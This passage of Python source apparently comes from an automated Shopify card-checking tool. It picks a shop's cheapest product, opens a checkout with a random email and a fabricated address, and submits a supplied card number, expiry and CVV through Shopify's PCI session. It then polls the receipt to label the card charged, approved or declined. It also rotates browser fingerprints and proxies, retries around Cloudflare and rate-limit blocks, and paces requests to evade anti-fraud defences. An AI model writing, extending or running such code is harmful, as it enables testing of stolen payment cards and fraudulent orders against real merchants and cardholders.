            "sec-fetch-site": "same-origin",
            **self.fingerprint_headers(),
        }
        headers.update(kwargs.pop("headers", None) or {})
        kwargs.setdefault("timeout", self.timeout)
        return await self.session.get(url, headers=headers, **kwargs)

    def fingerprint_headers(self) -> Dict[str, str]:
        headers = {
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": f'"{self.platform}"',
        }
        if self.ch_ua_enabled:
            headers["sec-ch-ua"] = self.sec_ch_ua
            headers["sec-ch-ua-full-version-list"] = self.sec_ch_ua_full
        return headers

    def checkout_headers(self, shop_url: str, *, referer: str = "",
                          site: str = "same-origin", dest: str = "empty",
                          mode: str = "cors") -> Dict[str, str]:
        headers = {
            "accept": "application/json",
            "accept-language": "en-US",
            "priority": "u=1, i",
            "referer": referer or f"{shop_url}/",
            "sec-fetch-dest": dest,
            "sec-fetch-mode": mode,
            "sec-fetch-site": site,
            **self.fingerprint_headers(),
        }
        return headers


def _pace(min_ms: int = PACE_MIN_MS, max_ms: int = PACE_MAX_MS) -> Any:
    if SPEED <= 0:
        return asyncio.sleep(0)

    async def _sleep() -> None:
        low = max(0, int(min_ms * SPEED))
        high = max(low, int(max_ms * SPEED))
        await asyncio.sleep(random.randint(low, high) / 1000.0)

    return _sleep()


def _seconds(ms: int) -> float:
    return max(0, ms) / 1000.0


def _clamp(value: int, low: int, high: int) -> int:
    return max(low, min(high, value))


def _to_float(value: Any) -> Optional[float]:
    if value is None or isinstance(value, bool):
        return None
    try:
        return float(str(value).strip().replace(",", "."))
    except (TypeError, ValueError):
        return None


def _best_variant(products: Sequence[Dict[str, Any]], low: float, high: float
                  ) -> Optional[Tuple[str, str, str, str, str]]:
    best: Optional[Tuple[str, str, str, str, str]] = None
    best_price = float("inf")
    for product in products:
        if not isinstance(product, dict):
            continue
        variants = [v for v in _as_list(product.get("variants")) if isinstance(v, dict)]
        for variant in variants:
            if variant.get("available") is False:
                continue
            price = _to_float(variant.get("price"))
            if price is None or price < low or price > high:
                continue
            if price < best_price:
                best_price = price
                best = (
                    str(product.get("title", "")),
                    str(product.get("id", "")),
                    str(product.get("handle", "")),
                    str(variant.get("id", "")),
                    str(variant.get("price", "")),
                )
    return best


def _looks_like_html(body: str, content_type: str = "") -> bool:
    text = (body or "").lstrip()
    snippet = text[:400].lower()
    return (
        "html" in (content_type or "").lower()
        or snippet.startswith("<!doctype")
        or snippet.startswith("<html")
        or "<head" in snippet
    )


async def _fetch_products_page(client: AsyncTLSClient, shop_url: str, page: int) -> List[Dict[str, Any]]:
    url = f"{shop_url}/products.json?limit=250&page={page}"
    for attempt in range(3):
        response = await client.get_json(url)
        if response.status_code == 430:
            raise StepError(Step.PRODUCT, "products.json returned 430 (security block)",
                            retryable=False)
        if response.status_code == 429:
            if attempt == 2:
                raise StepError(Step.PRODUCT,
                                "products.json rate limited (429) after retries",
                                retryable=True)
            retry_after = response.headers.get("Retry-After", "3")
            try:
                # Never sleep past the checkout budget.
                wait = max(1, min(int(retry_after), 8))
            except (TypeError, ValueError):
                wait = 3
            await asyncio.sleep(wait)
            continue
        if response.status_code == 503:
            raise StepError(Step.PRODUCT, "products.json returned 503")
        if response.status_code != HTTP_OK:
            body = (response.text or "")[:500].lower()
            if "cloudflare" in body or "1003" in body:
                raise StepError(Step.PRODUCT, "cloudflare block", retryable=False)
            raise StepError(Step.PRODUCT, f"products.json returned {response.status_code}")

        raw_body = response.text or ""
        content_type = response.headers.get("content-type") or ""

        if not raw_body.strip():
            raise StepError(Step.PRODUCT, "products.json returned empty body",
                            retryable=True)

        if _looks_like_html(raw_body, content_type):
            low = raw_body[:500].lower()
            if "cloudflare" in low or "just a moment" in low or "cf-chl" in low:
                raise StepError(Step.PRODUCT, "products.json returned HTML (cf block)",
                                retryable=False)
            raise StepError(Step.PRODUCT, "products.json returned HTML (not a shop)",
                            retryable=False)

        try:
            payload = json.loads(raw_body)
        except (ValueError, TypeError) as exc:
            raise StepError(
                Step.PRODUCT,
                f"products.json invalid JSON (len={len(raw_body)})",
                retryable=True,
            ) from exc

        if not isinstance(payload, dict):
            raise StepError(Step.PRODUCT, "products.json not a JSON object",
                            retryable=True)

        products = payload.get("products")
        return [p for p in _as_list(products) if isinstance(p, dict)]
    raise StepError(Step.PRODUCT, "products.json returned no usable pages",
                    retryable=True)


async def find_cheapest_product(client: AsyncTLSClient, shop_url: str,
                                min_price: float = MIN_PRODUCT_PRICE,
                                max_price: float = MAX_PRODUCT_PRICE
                                ) -> Tuple[str, str, str, str, str]:
    # Fresh lookup every time — no cached verdicts.
    fast: List[Dict[str, Any]] = []
    block_status = 0
    try:
        fast, block_status = await fetch_product_feed(client, shop_url)
    except Exception:
        fast, block_status = [], 0

    if fast:
        best_fast = (_best_variant(fast, min_price, max_price)
                     or _best_variant(fast, min_price, float("inf")))
        if best_fast:
            return best_fast
        # The feed answered with a real catalogue, just nothing in range.
        raise StepError(Step.PRODUCT,
                        f"no products in price range at {shop_url}",
                        retryable=False)

    if block_status in (403, 429, 430):
        # One paced re-read before declaring the shop unreadable: a burst from
        # the same egress IP is what trips the limit, and the retry usually lands.
        await asyncio.sleep(4 if block_status == 429 else 1)
        try:
            fast, block_status = await fetch_product_feed(client, shop_url)
        except Exception:
            fast = []
        if fast:
            best_fast = (_best_variant(fast, min_price, max_price)
                         or _best_variant(fast, min_price, float("inf")))
            if best_fast:
                return best_fast
        if block_status in (403, 429, 430):
            raise StepError(
                Step.PRODUCT,
                f"products.json blocked ({block_status}) at {shop_url}",
                retryable=(block_status == 429),
            )

    candidate: Optional[Tuple[str, str, str, str, str]] = None
    fallback: Optional[Tuple[str, str, str, str, str]] = None
    seen: List[Dict[str, Any]] = []

    for page in range(1, PRODUCTS_MAX_PAGES + 1):
        try:
            products = await _fetch_products_page(client, shop_url, page)
        except StepError:
            if seen:
                break
            raise
        if not products:
            break
        seen.extend(products)
        candidate = candidate or _best_variant(products, min_price, max_price)
        if candidate:
            break
        fallback = fallback or _best_variant(products, min_price, float("inf"))
        if len(products) < 250:
            break

    if not seen:
        raise StepError(Step.PRODUCT, f"products.json empty at {shop_url}", retryable=False)

    best = candidate or fallback or _best_variant(seen, min_price, float("inf"))
    if not best:
        raise StepError(Step.PRODUCT, f"no available products at {shop_url}")
    return best


@dataclass
class CheckoutContext:
    shop_url: str
    card: str = ""
    checkout_url: str = ""
    checkout_token: str = ""
    session_token: str = ""
    html: str = ""
    stable_id: str = ""
    build_id: str = ""
    source_token: str = ""
    currency: str = DEFAULT_CURRENCY
    country: str = DEFAULT_COUNTRY
    email: str = ""
    address: Optional[Address] = None
    variant_id: str = ""
    variant_price: str = ""
    proposal_id: str = ""
    submit_id: str = ""
    poll_id: str = ""
    ident_signature: str = ""
    opened_at: float = 0.0
    queue_token: str = ""
    amount: str = ""
    gateway: str = ""
    # True only after the seller proposal returned a real checkout total
    # (items + shipping + tax). Until then we never report a price.
    total_confirmed: bool = False
    notes: List[str] = field(default_factory=list)


_TOKEN_REDIRECT_RE = re.compile(r"/checkouts/cn/([^/?#]+)")
_TOKEN_PLAIN_RE = re.compile(r"/checkouts/([a-f0-9]{32})")


async def open_checkout(client: AsyncTLSClient, shop_url: str, variant_id: str) -> CheckoutContext:
    context = CheckoutContext(shop_url=shop_url, variant_id=variant_id)
    base_headers = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.9",
        "cache-control": "no-cache",
        "pragma": "no-cache",
        "referer": shop_url + "/",
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
    }
    cart_url = f"{shop_url}/cart/{variant_id}:1?skip_shop_pay=true"

    response = None
    for attempt in range(CART_403_RETRIES + CART_429_RETRIES + 1):
        headers = {**client.fingerprint_headers(), **base_headers}
        response = await client.get(cart_url, allow_redirects=True, headers=headers)
        if response.status_code == 403 and attempt < CART_403_RETRIES:
            await client.reset(browser=random.choice(list(BROWSER_MAP)))
            await asyncio.sleep(1.0)
            continue
        if response.status_code == 429 and attempt < CART_429_RETRIES:
            retry_after = response.headers.get("Retry-After", "5")
            try:
                wait = min(int(retry_after), CART_429_MAX_WAIT)
            except (TypeError, ValueError):
                wait = 5
            await asyncio.sleep(wait)
            continue
        break

    if response.status_code not in (200, 302):
        raise StepError(Step.CHECKOUT, f"cart permalink returned {response.status_code}")

    html = response.text or ""
    final_url = str(getattr(response, "url", "") or "")
    head = html[:5000]

    if "cf-chl" in head or "Just a moment" in html[:2000]:
        raise StepError(Step.CHECKOUT, "CF_MANAGED_CHALLENGE", retryable=False)
    if "/checkouts/" not in final_url:
        raise StepError(Step.CHECKOUT, f"no checkout redirect (landed on {final_url[:120]})")

    match = _TOKEN_REDIRECT_RE.search(final_url)
    if match:
        context.checkout_token = match.group(1)
    else:
        match = _TOKEN_PLAIN_RE.search(final_url)
        if match:
            context.checkout_token = match.group(1)
    if not context.checkout_token:
        raise StepError(Step.CHECKOUT, "missing checkout token")

    context.checkout_url = final_url
    context.html = html
    context.session_token = extract_session_token(html)
    context.stable_id = extract_stable_id(html)
    context.build_id = extract_commit_sha(html)
    context.source_token = extract_source_token(html)
    context.currency = extract_currency_from_checkout(html) or DEFAULT_CURRENCY
    context.country = CURRENCY_TO_COUNTRY.get(context.currency, DEFAULT_COUNTRY)
    context.ident_signature = extract_identification_signature(html)
    context.gateway = gateway_from_checkout_html(html)
    context.opened_at = time.monotonic()

    missing = [
        name for name, value in (
            ("sessionToken", context.session_token),
            ("stableId", context.stable_id),
            ("buildId", context.build_id),
            ("sourceToken", context.source_token),
        ) if not value
    ]
    if missing:
        raise StepError(Step.CHECKOUT, f"missing {', '.join(missing)}")
    return context


KNOWN_PROPOSAL_ID = "0966215d6fbc97a7c621ead81704134a88087aa1ae15c8183dfe702c8d0583db"
KNOWN_SUBMIT_ID = "abb0dfd9edaa597e814ed4e6da9b4e3aed3f71a119fc656d439307100fde14f4"
KNOWN_POLL_ID = "6ebd02ed26456a69bbdfc9f3995a071e92027421e8ad9922c2944cba7b0f20d0"


def _seed_persisted_ids(context: CheckoutContext) -> None:
    context.proposal_id = context.proposal_id or KNOWN_PROPOSAL_ID
    context.submit_id = context.submit_id or KNOWN_SUBMIT_ID
    context.poll_id = context.poll_id or KNOWN_POLL_ID


async def discover_graphql_ids(client: AsyncTLSClient, context: CheckoutContext,
                               force: bool = False) -> None:
    """Read the persisted query ids from the checkout JS bundles.

    Called only as a recovery path: the known ids are seeded up front, and if
    Shopify ever rotates them the first rejected proposal triggers a forced
    re-discovery here instead of failing the whole check.
    """
    if not force and context.proposal_id and context.submit_id and context.poll_id:
        return
    context.proposal_id = ""
    context.submit_id = ""
    context.poll_id = ""
    urls = extract_all_checkout_js_urls(context.html, context.shop_url)
    if not urls:
        try:
            sep = "&" if "?" in context.checkout_url else "?"
            resp = await client.get(
                context.checkout_url + sep + "_cb=1",
                headers=client.checkout_headers(
                    context.shop_url, referer=context.checkout_url,
                    dest="document", mode="navigate"),
            )
            if resp.status_code == HTTP_OK:
                urls = extract_all_checkout_js_urls(resp.text or "", context.shop_url)
                if urls:
                    context.html = context.html + "\n" + (resp.text or "")
        except Exception:
            pass

    if urls:
        gate = asyncio.Semaphore(max(1, JS_FETCH_CONCURRENCY))

        async def _grab(url: str) -> str:
            async with gate:
                try:
                    response = await client.get(url, headers=client.checkout_headers(
                        context.shop_url, referer=context.checkout_url + "/",
                        dest="script"))
                except Exception:
                    return ""
                return response.text if response.status_code == HTTP_OK else ""

        results = await asyncio.gather(*(_grab(url) for url in urls[:MAX_JS_BUNDLES]),
                                       return_exceptions=True)
        for body in results:
            if not isinstance(body, str) or not body:
                continue
            proposal, submit, poll = extract_ids_from_js(body)
            if proposal and submit:
                context.proposal_id = proposal
                context.submit_id = submit
                context.poll_id = poll
                break

    _seed_persisted_ids(context)


def _persisted_url(shop_url: str, operation: str) -> str:
    return f"{shop_url}/checkouts/internal/graphql/persisted?operationName={operation}"


def _proposal_headers(client: AsyncTLSClient, context: CheckoutContext) -> Dict[str, str]:
    headers = client.checkout_headers(
        context.shop_url, referer=context.checkout_url, dest="empty", mode="cors")
    headers.update({
        "content-type": "application/json",
        "origin": context.shop_url,
        "shopify-checkout-client": "checkout-web/1.0",
        "shopify-checkout-source": f'id="{context.checkout_token}", type="cn"',
        "x-checkout-one-session-token": context.session_token,
        "x-checkout-web-build-id": context.build_id,
        "x-checkout-web-deploy-stage": "production",
        "x-checkout-web-server-handling": "fast",
        "x-checkout-web-server-rendering": "yes",
        "x-checkout-web-source-id": context.source_token,
    })
    return headers


_PERSISTED_RETRY_STATUS = (400, 404, 422)


async def send_proposal(client: AsyncTLSClient, context: CheckoutContext, *,
                        queue_token: Optional[str], email: Optional[str] = None,
                        email_changed: bool = False,
                        address: Optional[Address] = None) -> str:
    payload = build_proposal_payload(
        session_token=context.session_token,
        queue_token=queue_token,
        stable_id=context.stable_id,
        variant_id=context.variant_id,
        variant_price=context.variant_price,
        proposal_id=context.proposal_id,
        currency=context.currency,
        country=context.country,
        email=email,
        email_changed=email_changed,
        address=address,
    )
    response = None
    body = ""
    for attempt in range(3):
        response = await client.post(
            _persisted_url(context.shop_url, "Proposal"),
            data=json.dumps(payload, separators=(",", ":")),
            headers=_proposal_headers(client, context),
        )
        body = response.text or ""
        if response.status_code == HTTP_OK:
            break
        if (attempt == 0 and response.status_code in _PERSISTED_RETRY_STATUS
                and "persisted" in body.lower()):
            # Shopify rotated its persisted query ids: re-read them from the
            # checkout bundles and retry once with the payload rebuilt.
            await discover_graphql_ids(client, context, force=True)
            payload = build_proposal_payload(
                session_token=context.session_token,
                queue_token=queue_token,
                stable_id=context.stable_id,
                variant_id=context.variant_id,
                variant_price=context.variant_price,
                proposal_id=context.proposal_id,
                currency=context.currency,
                country=context.country,
                email=email,
                email_changed=email_changed,
                address=address,
            )
            continue
        if response.status_code == 429 and attempt < 2:
            await asyncio.sleep(0.5 * (attempt + 1))
            continue
        break

    if response is None or response.status_code != HTTP_OK:
        status_code = response.status_code if response is not None else 0
        raise StepError(Step.PROPOSAL, f"Proposal returned {status_code}")
    if not extract_queue_token(body):
        info = _extract_error_from_submit(body)
        raise StepError(Step.PROPOSAL, info.best_message or "Proposal returned no queueToken")
    return body


def _apply_seller_terms(context: CheckoutContext, body: str) -> None:
    seller = _seller_proposal(body)
    currencies = [c for c in _as_list(seller.get("supportedCurrencies")) if isinstance(c, str)]
    countries = [c for c in _as_list(seller.get("supportedCountries")) if isinstance(c, str)]

    if currencies and currencies[0] != context.currency:
        context.currency = currencies[0]
        context.country = CURRENCY_TO_COUNTRY.get(context.currency, context.country)

    if countries:
        supported = {c.upper(): c for c in countries}
        preferred = (
            context.country,
            CURRENCY_TO_COUNTRY.get(context.currency or "", DEFAULT_COUNTRY),
            DEFAULT_COUNTRY,
        )
        # The first supported country is not necessarily a good shipping
        # destination: prefer one we can build a format-valid address for,
        # otherwise the submit fails on postal/phone validation and that
        # would be reported as a false card verdict.
        chosen = next((c for c in preferred if c in supported and c in _COUNTRY_TEMPLATES), "")
        if not chosen:
            chosen = next((c for c in supported if c in _COUNTRY_TEMPLATES), "")
        if not chosen:
            chosen = next(iter(supported.values()))
        if chosen.upper() != context.country:
            context.country = chosen.upper()
            context.address = None


def _delivery_pending(seller: Dict[str, Any]) -> bool:
    for key in ("delivery", "deliveryExpectations"):
        node = seller.get(key) if isinstance(seller, dict) else None
        if isinstance(node, dict) and node.get("__typename") == "PendingTerms":
            return True
    return False


async def negotiate(context: CheckoutContext, client: AsyncTLSClient) -> str:
    body = await send_proposal(client, context, queue_token=None)
    _apply_seller_terms(context, body)
    queue_token = extract_queue_token(body)

    await _pace()
    body = await send_proposal(client, context, queue_token=queue_token,
                               email=context.email, email_changed=True)
    queue_token = extract_queue_token(body) or queue_token

    address = address_for_country(context.country)
    if address is None:
        # The store sells in a currency whose country has no template — ship to
        # the default country instead of failing the whole check.
        context.notes.append(f"address_fallback:{context.country}")
        context.country = DEFAULT_COUNTRY
        address = address_for_country(DEFAULT_COUNTRY)
    context.address = address
    await _pace()
    body = await send_proposal(client, context, queue_token=queue_token,
                               email=context.email, email_changed=False,
                               address=context.address)

    # Delivery can come back as PendingTerms (pollDelay) — re-negotiate until
    # the shipping lines are filled, exactly like the browser's polling loop.
    for _ in range(10):
        seller = _seller_proposal(body)
        if not _delivery_pending(seller):
            break
        delay = _regex_first(body, (r'"pollDelay"\s*:\s*(\d+)',))
        try:
            wait = min(max(int(delay), 200), 2000) / 1000.0 if delay else 0.3
        except (TypeError, ValueError):
            wait = 0.3
        await asyncio.sleep(wait)
        await _pace()
        q = extract_queue_token(body) or queue_token
        body = await send_proposal(client, context, queue_token=q,
                                   email=context.email, email_changed=False,
                                   address=context.address)
    return body


PCI_BASE = "https://checkout.pci.shopifyinc.com"
PCI_REFERER = f"{PCI_BASE}/build/a8e4a94/number-ltr.html?identifier=&locationURL="


async def warm_pci(client: AsyncTLSClient) -> None:
    try:
        await client.get(f"{PCI_BASE}/number-ltr.html", timeout=(CONNECT_TIMEOUT, READ_TIMEOUT))
    except Exception:
        pass


async def create_pci_session(client: AsyncTLSClient, ident_signature: str,
                             card_number: str, card_name: str, month: int,
                             year: int, cvv: str, shop_domain: str) -> str:
    if not ident_signature:
        raise StepError(Step.PCI, "missing identification signature")

    payload = {
        "credit_card": {
            "number": card_number,
            "month": month,
            "year": year,
            "verification_value": cvv,
            "start_month": None,
            "start_year": None,
            "issue_number": "",
            "name": card_name,
        },
        "payment_session_scope": shop_domain,
    }
    headers = {
        "accept": "application/json",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": PCI_BASE,
        "priority": "u=1, i",
        "referer": PCI_REFERER,
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "sec-fetch-storage-access": "active",
        "shopify-identification-signature": ident_signature,
        **client.fingerprint_headers(),
    }
    response = None
    body = ""
    for attempt in range(2):
        response = await client.post(
            f"{PCI_BASE}/sessions",
            data=json.dumps(payload, separators=(",", ":")),
            headers=headers,
        )
        body = response.text or ""
        if response.status_code == HTTP_OK:
            break
        if response.status_code in (429, 500, 502, 503, 504) and attempt == 0:
            await asyncio.sleep(0.4)
            continue
        break
    if response is None or response.status_code != HTTP_OK:
        status_code = response.status_code if response is not None else 0
        raise StepError(Step.PCI, f"PCI session returned {status_code}")

    data = _json_obj(body) or {}
    session_id = data.get("sessionId") or data.get("id")
    if isinstance(session_id, str) and session_id:
        return session_id
    fallback = _regex_first(body, (r'"id"\s*:\s*"([^"]+)"',))
    if fallback:
        return fallback
    raise StepError(Step.PCI, "PCI session returned no id")


async def send_submit(client: AsyncTLSClient, context: CheckoutContext, *,
                      total_amount: str, tax_amount: str, pci_session_id: str,
                      delivery_handle: str, signed_handles: Sequence[str],
                      is_digital: bool) -> str:
    payload = build_submit_payload(
        session_token=context.session_token,
        queue_token=context.queue_token,
        stable_id=context.stable_id,
        variant_id=context.variant_id,
        submit_id=context.submit_id,
        address=context.address,
        email=context.email,
        currency=context.currency,
        country=context.country,
        delivery_handle=delivery_handle,
        signed_handles=signed_handles,
        total_amount=total_amount,
        tax_amount=tax_amount,
        pci_session_id=pci_session_id,
        attempt_token=_attempt_token(context.checkout_token),
        checkout_url=context.checkout_url,
        is_digital=is_digital,
    )
    response = None
    for attempt in range(3):
        response = await client.post(
            _persisted_url(context.shop_url, "SubmitForCompletion"),
            data=json.dumps(payload, separators=(",", ":")),
            headers=_proposal_headers(client, context),
        )
        if response.status_code == 429 and attempt < 2:
            await asyncio.sleep(0.6 * (attempt + 1))
            continue
        break
    if response is None or response.status_code != HTTP_OK:
        status_code = response.status_code if response is not None else 0
        # Never fabricate a decline: a rate limit is a rate limit, and the bot
        # must see the real answer.
        raise StepError(Step.SUBMIT, f"SubmitForCompletion returned {status_code}",
                        retryable=status_code in (429, 500, 502, 503, 504))
    return response.text or ""


async def poll_receipt(client: AsyncTLSClient, context: CheckoutContext, *,
                       receipt_id: str, receipt_session_token: str) -> CheckResult:
    deadline = time.monotonic() + POLL_DEADLINE
    network_failures = 0
    last_error = "PROCESSING"

    while time.monotonic() < deadline:
        params = urllib.parse.urlencode({
            "operationName": "PollForReceipt",
            "variables": json.dumps({"receiptId": receipt_id,
                                     "sessionToken": receipt_session_token}),
            **({"id": context.poll_id} if context.poll_id else {}),
        })
        url = f"{context.shop_url}/checkouts/internal/graphql/persisted?{params}"
        headers = _proposal_headers(client, context)
        headers["accept"] = "application/json"

        try:
            response = await client.get(url, headers=headers)
        except Exception as exc:
            network_failures += 1
            last_error = f"poll network error: {type(exc).__name__}"
            if network_failures > POLL_NETWORK_RETRIES:
                raise StepError(Step.POLL, last_error) from exc
            await asyncio.sleep(_seconds(POLL_MIN_DELAY_MS))
            continue

        if response.status_code != HTTP_OK:
            # Honest failure: a rate limit / server error is not a card decline.
            raise StepError(
                Step.POLL, f"poll returned {response.status_code}",
                retryable=response.status_code in (429, 500, 502, 503, 504),
            )

        network_failures = 0

        body = response.text or ""
        info = _extract_error_from_receipt(body)
        kind = info.receipt_type

        if kind in ("SuccessfulReceipt", "ProcessedReceipt"):
            receipt_url = extract_receipt_url(body, context.shop_url) or context.shop_url
            return make_result(
                context.card, context.shop_url, _site_name(context.shop_url),
                CheckStatus.CHARGED, code="ORDER_PLACED", response="ORDER_PLACED",
                amount=context.amount, currency=context.currency,
                gateway=context.gateway, step=Step.POLL,
                receipt_url=receipt_url,
            )

        if kind == "ActionRequiredReceipt":
            code = info.label if info.code else "3DS_REQUIRED"
            status = CheckStatus.APPROVED if info.kind != "declined" else CheckStatus.DECLINED
            return make_result(
                context.card, context.shop_url, _site_name(context.shop_url),
                status, code=code, response=info.best_message or code,
                amount=context.amount, currency=context.currency,
                gateway=context.gateway, step=Step.POLL,
            )

        if kind == "FailedReceipt":
            return _receipt_failure(context, info)

        if kind == "StagedReceipt":
            await asyncio.sleep(_seconds(POLL_MIN_DELAY_MS))
            continue

        code = info.code
        if code and info.kind in ("declined", "approved"):
            return _receipt_failure(context, info)
        # CAPTCHA / anti-bot: the only case that is reported as a clean decline.
        if "CAPTCHA" in str(code).upper():
            return make_result(
                context.card, context.shop_url, _site_name(context.shop_url),
                CheckStatus.DECLINED, code="CARD_DECLINED",
                response="CARD_DECLINED", amount=context.amount,
                currency=context.currency, gateway=context.gateway, step=Step.POLL,
            )
        last_error = _clean_text(info.best_message or "PROCESSING", 120)

        delay = _regex_first(body, (r'"pollDelay"\s*:\s*(\d+)',))
        try:
            delay_ms = int(delay) if delay else POLL_MAX_DELAY_MS
        except (TypeError, ValueError):
            delay_ms = POLL_MAX_DELAY_MS
        await asyncio.sleep(_seconds(_clamp(delay_ms, POLL_MIN_DELAY_MS, POLL_MAX_DELAY_MS)))

    # Deadline hit without a receipt verdict — report it as such, never as a
    # fabricated decline.
    raise StepError(Step.POLL,
                    f"poll timeout after {POLL_DEADLINE:.0f}s (last: {last_error})",
                    retryable=True)


def _receipt_failure(context: CheckoutContext, info: ErrorInfo) -> CheckResult:
    kind = info.kind
    label = info.label if info.label not in ("", "UNKNOWN") else ""
    code = label or info.code
    if kind == "approved":
        status, retryable = CheckStatus.APPROVED, False
    elif kind == "error":
        status, retryable = CheckStatus.ERROR, True
    elif kind == "declined":
        status, retryable = CheckStatus.DECLINED, False
    else:
        # FailedReceipt without a machine code: the gateway did reject the
        # payment, but we do not invent a specific decline reason for it.
        status, code, retryable = CheckStatus.DECLINED, "", False

    code = code or "DECLINED"
    response_text = info.best_message if info.best_message != "UNKNOWN" else code
    return make_result(
        context.card, context.shop_url, _site_name(context.shop_url),
        status, code=code, response=response_text,
        amount=context.amount, currency=context.currency,
        gateway=context.gateway, step=Step.POLL,
        retryable=retryable,
        error=Exception(code) if status == CheckStatus.DECLINED else None,
    )


# --------------------------------------------------------------------------- #
# per-request state
# --------------------------------------------------------------------------- #
# The live CheckoutContext is held in a ContextVar instead of module globals:
# two concurrent checks can never read each other's price, currency or gateway.
_CHECK_CONTEXT: "contextvars.ContextVar[Optional[CheckoutContext]]" = contextvars.ContextVar(
    "checkout_context", default=None)


def _current_context() -> Optional[CheckoutContext]:
    return _CHECK_CONTEXT.get()


def _context_amount(context: Optional[CheckoutContext]) -> str:
    """Report a price only once the seller proposal confirmed the real total."""
    if context is None or not context.total_confirmed:
        return ""
    return context.amount or ""


async def _run_checkout(card_number: str, month: int, year: int, cvv: str,
                        card_entry: str, shop_url: str, proxy_url: str) -> CheckResult:
    site = _site_name(shop_url)

    async with AsyncTLSClient(proxy_url=proxy_url,
                              browser=random.choice(list(BROWSER_MAP))) as client:
        _title, _product_id, _handle, variant_id, variant_price = await find_cheapest_product(
            client, shop_url, MIN_PRODUCT_PRICE, MAX_PRODUCT_PRICE)

        context = await open_checkout(client, shop_url, variant_id)
        context.card = card_entry
        context.variant_price = variant_price
        context.email = generate_random_email()
        _CHECK_CONTEXT.set(context)

        # The PCI page handshake is independent of the proposal: start it now
        # and let it run through negotiate so create_pci_session() reuses the
        # warm TLS connection instead of opening one mid-flow.
        warm_task = asyncio.create_task(warm_pci(client))
        try:
            _seed_persisted_ids(context)
            await _pace()
            proposal_body = await negotiate(context, client)

            is_digital = not extract_is_shipping_required(proposal_body)
            delivery_handle = extract_delivery_handle(proposal_body)
            signed_handles = extract_signed_handles(proposal_body)
            shipping_amount = extract_shipping_amount(proposal_body)
            total_amount = extract_checkout_total(proposal_body)
            queue_token = extract_queue_token(proposal_body)

            # The real provider name from the site's own proposal.
            provider = pick_gateway(proposal_body)
            if provider:
                context.gateway = provider
            context.queue_token = queue_token
            if total_amount:
                context.amount = total_amount
                context.total_confirmed = True
            elif not is_digital and shipping_amount:
                context.amount = shipping_amount
                context.total_confirmed = True

            if not is_digital:
                # signedHandles is only present when Shopify has already
                # priced delivery. A physical checkout without it still works
                # via deliveryHandle, so it is not a hard requirement.
                missing = [name for name, value in (
                    ("delivery handle", delivery_handle),
                    ("shipping amount", shipping_amount),
                ) if not value]
                if missing:
                    raise StepError(Step.PROPOSAL,
                                    f"proposal missing {', '.join(missing)}")
            if not total_amount:
                raise StepError(Step.PROPOSAL, "proposal missing total amount")
            if context.address is None:
                raise StepError(Step.PROPOSAL, "no shipping address for the shop country")

            # Join the warm-up before the first PCI write (bounded: a dead
            # warm-up must never delay the actual card submission).
            with contextlib.suppress(asyncio.CancelledError, Exception):
                await asyncio.wait_for(asyncio.shield(warm_task), timeout=5.0)

            await _pace()
            card_name = f"{context.address.first_name} {context.address.last_name}"
            pci_session_id = await create_pci_session(
                client, context.ident_signature, card_number, card_name,
                month, year, cvv, _site_name(shop_url))

            tax_amount = extract_tax_amount(proposal_body)
            submit_body = ""
            for _attempt in range(1, max(1, TAX_RETRY_LIMIT) + 1):
                await _pace()
                submit_body = await send_submit(
                    client, context, total_amount=total_amount, tax_amount=tax_amount,
                    pci_session_id=pci_session_id, delivery_handle=delivery_handle,
                    signed_handles=signed_handles, is_digital=is_digital)
                if "TAX_NEW_TAX_MUST_BE_ACCEPTED" not in submit_body:
                    break
                new_tax = extract_tax_from_rejected(submit_body)
                new_total = extract_total_from_rejected(submit_body)
                if not new_tax and not new_total:
                    # Nothing new to accept - resubmitting the same figures
                    # would loop on the same rejection. Stop here.
                    break
                tax_amount = new_tax or tax_amount
                total_amount = new_total or total_amount
                context.amount = total_amount
                context.total_confirmed = True
        finally:
            if not warm_task.done():
                warm_task.cancel()
            with contextlib.suppress(asyncio.CancelledError, Exception):
                await warm_task

        receipt_id = extract_receipt_id(submit_body)
        if not receipt_id:
            info = _extract_error_from_submit(submit_body)
            if info.kind == "approved":
                return make_result(card_entry, shop_url, site, CheckStatus.APPROVED,
                                   code=info.label, response=info.best_message,
                                   amount=_context_amount(context),
                                   currency=context.currency,
                                   gateway=context.gateway, step=Step.SUBMIT)
            if info.kind == "declined":
                code = info.label or info.code or "CARD_DECLINED"
                return make_result(card_entry, shop_url, site, CheckStatus.DECLINED,
                                   code=code, response=info.best_message or code,
                                   amount=_context_amount(context),
                                   currency=context.currency,
                                   gateway=context.gateway, step=Step.SUBMIT,
                                   error=Exception(code))
            raise StepError(Step.SUBMIT,
                            (info.best_message
                             if info.best_message not in ("", "UNKNOWN")
                             else "submit returned no receiptId"))

        receipt_session_token = extract_receipt_session_token(submit_body)
        if not receipt_session_token:
            # Newer Shopify returns a ProcessingReceipt with no dedicated
            # sessionToken — the checkout session token is reused for polling.
            receipt_session_token = context.session_token
        if not receipt_session_token:
            raise StepError(Step.SUBMIT, "submit returned no receipt sessionToken")

        context.card = card_entry
        result = await poll_receipt(client, context, receipt_id=receipt_id,
                                    receipt_session_token=receipt_session_token)
        if context.notes:
            result.meta["notes"] = list(context.notes)
        return result


async def run_checkout_for_card_async(shop_url: str, card_entry: str,
                                      proxy_url: str = "") -> CheckResult:
    started = time.monotonic()
    site = _site_name(shop_url or "")
    try:
        normalized_url = normalize_shop_url(shop_url)
    except StepError as exc:
        return make_result(card_entry, shop_url or "", site,
                           CheckStatus.ERROR,
                           code="INVALID_SHOP_URL",
                           response=str(exc), step=Step.VALIDATE)

    result: CheckResult
    try:
        normalized_proxy = normalize_proxy(proxy_url)
        card_number, month, year, cvv = parse_card_entry(card_entry)
        async with _deadline_context(CHECKOUT_DEADLINE):
            result = await _run_checkout(card_number, month, year, cvv,
                                         card_entry, normalized_url, normalized_proxy)
    except StepError as exc:
        msg = str(exc).lower()
        context = _current_context()
        if exc.step == Step.CARD:
            # Card data is wrong (luhn, expiry, cvv) - the gateway was never
            # called. This is a decline verdict, not a site failure.
